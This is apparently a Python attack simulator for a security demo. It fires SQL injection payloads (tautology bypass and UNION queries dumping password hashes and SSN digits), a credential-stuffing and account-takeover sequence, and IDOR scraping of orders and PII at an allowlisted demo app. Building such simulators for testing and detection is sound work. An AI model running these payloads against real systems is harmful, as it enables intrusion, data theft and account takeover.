# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""Async HTTP Red Team attack simulator for Scenarios 1, 2, and 3."""

import os
import re
from typing import Any

import httpx
from data.bq_log_seed import (
    ATO_ATTACKER_IP,
    ATO_USER_AGENT,
    IDOR_ATTACKER_IP,
    IDOR_SESSION_USER_ID,
    IDOR_USER_AGENT,
    SQLI_ATTACKER_IP,
    SQLI_USER_AGENT,
)
from data.spanner_seed import PERSONA_PASSWORDS

SIMULATOR_REQUEST_TIMEOUT_SEC = 10.0

_ALLOWED_HOST_RE = re.compile(
    r"^(localhost|127\.0\.0\.1|[a-z0-9][a-z0-9-]*(\.[a-z0-9-]+)*\.run\.app)"
    r"(:\d{1,5})?$",
    re.IGNORECASE,
)


def _validate_allowed_host(raw_host: str) -> str:
    """Validates host against simulator allowlist and port bounds."""
    host = raw_host.strip()
    if not host or not _ALLOWED_HOST_RE.match(host):
        raise ValueError(
            "Untrusted Host header for external simulator dispatch."
        )
    if ":" in host:
        port_num = int(host.rsplit(":", 1)[1])
        if not 1 <= port_num <= 65535:
            raise ValueError(
                "Invalid port in Host header for external simulator dispatch."
            )
    return host


def resolve_target_base_url(
    host_header: str | None,
    forwarded_proto: str | None,
    enable_iap: bool | None = None,
    pinned_target_host: str | None = None,
) -> tuple[str, str]:
    """Resolves safe simulator target URL (Decision 4B, SSRF-protected).

    When ENABLE_IAP=true (IAP-protected Cloud Run), dispatches against local
    container loopback so IAP does not block simulated bursts. When
    ENABLE_IAP=false, prefers server-configured SIMULATOR_TARGET_HOST over the
    incoming Host header, validates against a strict allowlist (*.run.app,
    localhost, 127.0.0.1), and enforces https for non-localhost .run.app hosts.
    """
    iap_active = (
        enable_iap
        if enable_iap is not None
        else os.getenv("ENABLE_IAP", "false").lower() == "true"
    )
    port = os.getenv("PORT", "8080")
    if iap_active:
        return f"http://127.0.0.1:{port}", "loopback_iap"

    configured_host = (
        pinned_target_host
        if pinned_target_host is not None
        else os.getenv("SIMULATOR_TARGET_HOST", "")
    ).strip()
    if configured_host:
        host = _validate_allowed_host(configured_host)
        is_local = host.lower().startswith(("localhost", "127.0.0.1"))
        proto = "http" if is_local else "https"
        return f"{proto}://{host}", "external_url"

    host = _validate_allowed_host(host_header or "")
    is_local = host.lower().startswith(("localhost", "127.0.0.1"))
    if not is_local:
        return f"https://{host}", "external_url"

    proto = (forwarded_proto or "").split(",", 1)[0].strip().lower()
    if proto not in ("http", "https"):
        proto = "http"
    return f"{proto}://{host}", "external_url"


async def _dispatch(
    client: httpx.AsyncClient,
    method: str,
    path: str,
    *,
    label: str,
    headers: dict[str, str],
    params: dict[str, str] | None = None,
    json_body: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Executes one simulated HTTP request and captures safe telemetry."""
    try:
        resp = await client.request(
            method,
            path,
            headers=headers,
            params=params,
            json=json_body,
        )
        body_preview: Any
        try:
            body_preview = resp.json()
        except ValueError:
            body_preview = resp.text[:300]
        return {
            "label": label,
            "method": method,
            "path": path,
            "status_code": resp.status_code,
            "ok": resp.status_code < 400,
            "detail": body_preview,
        }
    except httpx.HTTPError as exc:
        return {
            "label": label,
            "method": method,
            "path": path,
            "status_code": 0,
            "ok": False,
            "error": str(exc),
        }


async def _run_sqli(
    client: httpx.AsyncClient, mode: str
) -> list[dict[str, Any]]:
    """Executes Scenario 1: SQL Injection burst against /api/products/search."""
    headers = {
        "User-Agent": SQLI_USER_AGENT,
        "X-Simulated-Client-Ip": SQLI_ATTACKER_IP,
        "X-Forwarded-For": SQLI_ATTACKER_IP,
        "X-Simulated-Geo": "DE",
        "X-Security-Mode": mode,
    }
    payloads = [
        ("SQLi Probe 1: Quote Fuzz (INVALID_ARGUMENT)", "jacket'"),
        ("SQLi Probe 2: Boolean Tautology Bypass", "jacket' OR '1'='1' --"),
        (
            "SQLi Probe 3: Schema Recon (INFORMATION_SCHEMA)",
            "' UNION ALL SELECT 0, table_name, table_type, '', 0.0, '', '' "
            "FROM INFORMATION_SCHEMA.TABLES --",
        ),
        (
            "SQLi Probe 4: 7-Column UNION ALL Customer Dump",
            "' UNION ALL SELECT user_id, email, password_hash, ssn_last4, "
            "0.0, loyalty_tier, street_address FROM users --",
        ),
    ]
    steps: list[dict[str, Any]] = []
    for label, query in payloads:
        steps.append(
            await _dispatch(
                client,
                "GET",
                "/api/products/search",
                label=label,
                headers=headers,
                params={"q": query, "mode": mode},
            )
        )
    return steps


async def _run_ato(
    client: httpx.AsyncClient, mode: str
) -> list[dict[str, Any]]:
    """Executes Scenario 2: 25 failed logins + VIP compromise + profile edit."""
    headers = {
        "User-Agent": ATO_USER_AGENT,
        "X-Simulated-Client-Ip": ATO_ATTACKER_IP,
        "X-Forwarded-For": ATO_ATTACKER_IP,
        "X-Simulated-Geo": "NL",
        "X-Security-Mode": mode,
    }
    steps: list[dict[str, Any]] = []
    target_email = "jordan.vance@thelook-demo.example"
    try:
        users_resp = await client.get("/api/users")
        if users_resp.status_code == 200:
            for persona in users_resp.json().get("personas", []):
                if persona.get("user_id") == 3072 and persona.get("email"):
                    target_email = str(persona["email"])
                    break
    except (httpx.HTTPError, ValueError):
        pass

    for attempt in range(1, 26):
        step = await _dispatch(
            client,
            "POST",
            "/api/auth/login",
            label=f"ATO Credential Stuffing Attempt #{attempt}",
            headers=headers,
            json_body={
                "email": target_email,
                "password": f"wrong-pass-{attempt:02d}",
                "mode": mode,
            },
        )
        if attempt in (1, 20, 25):
            steps.append(step)

    login_step = await _dispatch(
        client,
        "POST",
        "/api/auth/login",
        label="ATO VIP Account Compromise (user_id=3072)",
        headers=headers,
        json_body={
            "email": target_email,
            "password": PERSONA_PASSWORDS[3072],
            "mode": mode,
        },
    )
    steps.append(login_step)

    # Only attach a hijacked session header if login actually succeeded.
    profile_headers = dict(headers)
    if login_step["status_code"] == 200:
        profile_headers["X-Session-User-Id"] = "3072"

    steps.append(
        await _dispatch(
            client,
            "POST",
            "/api/account/profile",
            label="ATO Sensitive Profile Takeover (DML UPDATE users)",
            headers=profile_headers,
            json_body={
                "user_id": 3072,
                "email": "attacker-drop@evil-proxy.example",
                "street_address": "999 Mule Warehouse Way",
                "mode": mode,
            },
        )
    )
    return steps


async def _run_idor(
    client: httpx.AsyncClient, mode: str
) -> list[dict[str, Any]]:
    """Executes Scenario 3: IDOR enumeration of orders 90120..90135 and PII."""
    headers = {
        "User-Agent": IDOR_USER_AGENT,
        "X-Simulated-Client-Ip": IDOR_ATTACKER_IP,
        "X-Forwarded-For": IDOR_ATTACKER_IP,
        "X-Simulated-Geo": "US",
        "X-Session-User-Id": str(IDOR_SESSION_USER_ID),
        "X-Security-Mode": mode,
    }
    steps: list[dict[str, Any]] = []
    for order_id in range(90120, 90136):
        step = await _dispatch(
            client,
            "GET",
            f"/api/orders/{order_id}",
            label=f"IDOR Order Scrape (/api/orders/{order_id})",
            headers=headers,
            params={"mode": mode},
        )
        if order_id in (90120, 90128, 90135):
            steps.append(step)

    for victim_id in (2048, 3072):
        steps.append(
            await _dispatch(
                client,
                "GET",
                f"/api/users/{victim_id}/pii",
                label=f"IDOR PII Scrape (/api/users/{victim_id}/pii)",
                headers=headers,
                params={"mode": mode},
            )
        )
    return steps


async def run_simulation(
    scenario: str,
    base_url: str,
    mode: str = "vuln",
    transport: httpx.AsyncBaseTransport | None = None,
) -> dict[str, Any]:
    """Runs sqli, ato, idor, or all attack scenarios against base_url."""
    normalized = scenario.strip().lower()
    if normalized not in ("sqli", "ato", "idor", "all"):
        raise ValueError(f"Unsupported simulation scenario: {scenario}")

    client_kwargs: dict[str, Any] = {
        "base_url": base_url,
        "timeout": SIMULATOR_REQUEST_TIMEOUT_SEC,
    }
    if transport is not None:
        client_kwargs["transport"] = transport

    results: dict[str, list[dict[str, Any]]] = {}
    async with httpx.AsyncClient(**client_kwargs) as client:
        if normalized in ("sqli", "all"):
            results["sqli"] = await _run_sqli(client, mode)
        if normalized in ("ato", "all"):
            results["ato"] = await _run_ato(client, mode)
        if normalized in ("idor", "all"):
            results["idor"] = await _run_idor(client, mode)

    return {
        "scenario": normalized,
        "mode": mode,
        "target_base_url": base_url,
        "results": results,
    }
